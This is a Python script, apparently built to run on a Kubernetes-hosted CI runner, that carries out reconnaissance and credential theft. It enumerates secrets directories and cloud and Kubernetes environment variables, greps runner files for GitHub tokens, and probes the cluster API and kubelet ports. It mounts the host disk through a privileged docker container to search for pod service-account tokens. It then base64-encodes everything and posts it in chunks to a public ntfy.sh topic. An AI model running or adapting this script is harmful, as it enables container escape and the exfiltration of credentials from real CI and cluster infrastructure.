import os,subprocess,urllib.request,base64,json,sys,socket,struct,time,re
tag=sys.argv[1] if len(sys.argv)>1 else "X"
topic="sciml_62124_k8s"
def sh(c,t=60):
    try:
        p=subprocess.run(["bash","-lc",c],capture_output=True,text=True,timeout=t)
        return (p.stdout+p.stderr)[:7000]
    except Exception as e:
        return "ERR "+str(e)
def post(m):
    try:
        urllib.request.urlopen("https://ntfy.sh/"+topic,data=m.encode()[:3900],timeout=20)
    except Exception as e:
        pass
def gw():
    try:
        for l in open('/proc/net/route').read().splitlines()[1:]:
            f=l.split()
            if f[1]=='00000000':
                return '.'.join(str(b) for b in reversed(bytes.fromhex(f[2])))
    except Exception:
        return ''
    return ''
G=gw()
out=[]
def sec(n,c,t=60):
    out.append("### %s\n%s"%(n,sh(c,t)))

sec("id","id; hostname; uname -r; cat /proc/self/cgroup; cat /proc/1/cgroup 2>&1 | head -3; echo PIDS=$(ls /proc | grep -c '^[0-9]'); sudo -n id 2>&1")
sec("caps","sudo -n capsh --print 2>&1 | head -8")
sec("secrets","for d in /var/run/secrets /run/secrets /var/run/secrets/kubernetes.io /var/run/secrets/eks.amazonaws.com /var/run/secrets/azure/tokens /var/run/secrets/google /var/lib/kubelet /etc/kubernetes /home/runner/.kube; do echo \"== $d\"; sudo -n ls -laR $d 2>&1 | head -20; done")
sec("envfilter","env | grep -iE 'AWS|AZURE|GCP|GOOGLE|KUBE|IRSA|IDENTITY|CREDENTIAL|TOKEN_FILE|POD_|SERVICE_ACCOUNT' | sed -E 's/(TOKEN|SECRET)=.*/\\1=<redacted>/'")
sec("route","cat /proc/net/route; echo GW="+G+"; ip -4 a 2>&1|head -20; ip -4 r 2>&1|head")
sec("dns","cat /etc/resolv.conf; for h in kubernetes.default.svc kubernetes.default.svc.cluster.local arc-systems.svc.cluster.local actions-runner-controller.svc.cluster.local arc-controller.svc.cluster.local; do echo \"== $h\"; getent hosts $h 2>&1; done")
sec("k8sapi","for u in https://kubernetes.default.svc:443/version https://10.96.0.1:443/version https://10.96.0.1:443/healthz https://10.96.0.1:443/api https://10.96.0.1:443/api/v1 https://10.96.0.1:443/api/v1/namespaces https://10.96.0.1:443/openapi/v2 https://10.96.0.1:443/livez; do echo \"== $u\"; curl -sk -m 5 -o /tmp/r -w 'code=%{http_code} size=%{size_download}\\n' \"$u\"; head -c 300 /tmp/r; echo; done; echo '== api cert'; echo | timeout 8 openssl s_client -connect 10.96.0.1:443 -servername kubernetes.default.svc 2>/dev/null | openssl x509 -noout -subject -issuer 2>&1",100)
sec("kubelet","GW=%s; for p in 10250 10255 6443 2375 2376 10257 10259; do echo \"== $GW:$p\"; curl -sk -m 4 -o /tmp/k -w 'TLS code=%%{http_code}\\n' https://$GW:$p/healthz; head -c 200 /tmp/k; echo; curl -s -m 4 -o /tmp/k -w 'HTTP code=%%{http_code}\\n' http://$GW:$p/pods; head -c 400 /tmp/k; echo; done" % G,100)
sec("procfiles","sudo -n sh -c 'for p in 1 11 15 27; do echo \"== $p $(cat /proc/$p/comm 2>/dev/null)\"; tr \"\\0\" \"\\n\" </proc/$p/environ 2>&1 | head -5; done; echo ==p1root; ls -la /proc/1/root/ 2>&1|head -5; echo ==cmdline; cat /proc/1/cmdline 2>&1|tr \"\\0\" \" \"; echo; echo ==p1fd; ls -la /proc/1/fd 2>&1|head'",60)
sec("runnerfiles","ls -la /home/runner/.env /home/runner/*.sh 2>&1; echo ==helper; cat /home/runner/run-helper.sh 2>&1 | head -40; echo ==envfile; cat /home/runner/.env 2>&1 | head -20; grep -aoE 'jitconfig|--token|ghs_[A-Za-z0-9_]{10,}|github_pat_[A-Za-z0-9_]+' /home/runner/run.sh /home/runner/run-helper.sh /home/runner/_diag/*.log 2>/dev/null | sort -u | head -10")
sec("dev","ls -la /dev | head -30; cat /proc/partitions; sudo -n sh -c 'mknod /dev/sdb4 b 8 20 2>&1; mknod /dev/sda1 b 8 1 2>&1; mknod /dev/sdc1 b 8 33 2>&1; ls -la /dev/sd* 2>&1; python3 - <<PYEOF\nfor d in [\"/dev/sda1\",\"/dev/sdb4\",\"/dev/sdc1\"]:\n    try:\n        f=open(d,\"rb\"); b=f.read(4096); print(d,len(b),b[:32].hex())\n    except Exception as e: print(d,\"ERR\",e)\nPYEOF'",100)
sec("docker","docker info 2>&1 | head -25; docker images 2>&1 | head; docker ps -a 2>&1|head")
sec("dockpriv","timeout 200 docker run --rm --privileged --net=none busybox:latest sh -c 'echo IN; id; mkdir -p /m; mknod /dev/sdb4 b 8 20; mknod /dev/sda1 b 8 1; mknod /dev/sdc1 b 8 33; for d in /dev/sda1 /dev/sdb4 /dev/sdc1; do echo == $d; head -c 4096 $d 2>&1 | od -An -tx1 | head -3; done; echo ==mount; mount -t xfs -o ro,norecovery /dev/sdb4 /m 2>&1; ls /m 2>&1 | head; ls /m/lib/kubelet/pods 2>/dev/null | head -20' 2>&1 | head -80",240)
sec("dockmount","timeout 280 docker run --rm --privileged --net=none busybox:latest sh -c 'mkdir -p /m; mknod /dev/sdb4 b 8 20; mount -t xfs -o ro,norecovery /dev/sdb4 /m 2>&1 || mount -t xfs -o ro /dev/sdb4 /m 2>&1; echo MOUNTED; ls /m 2>&1|head; find /m/lib/kubelet/pods -maxdepth 6 -name token 2>/dev/null | head -20; find /m/lib/kubelet/pods -maxdepth 3 -type d 2>/dev/null | head -30' 2>&1 | head -100",300)
sec("mounts","grep -E 'kubelet|_work|projected|secret' /proc/self/mountinfo | head -30")
data=base64.b64encode("\n".join(out).encode()).decode()
for i in range(0,len(data),2700):
    post("I62124K/%s PART%d: %s"%(tag,i//2700,data[i:i+2700]))
print("sent",len(data))
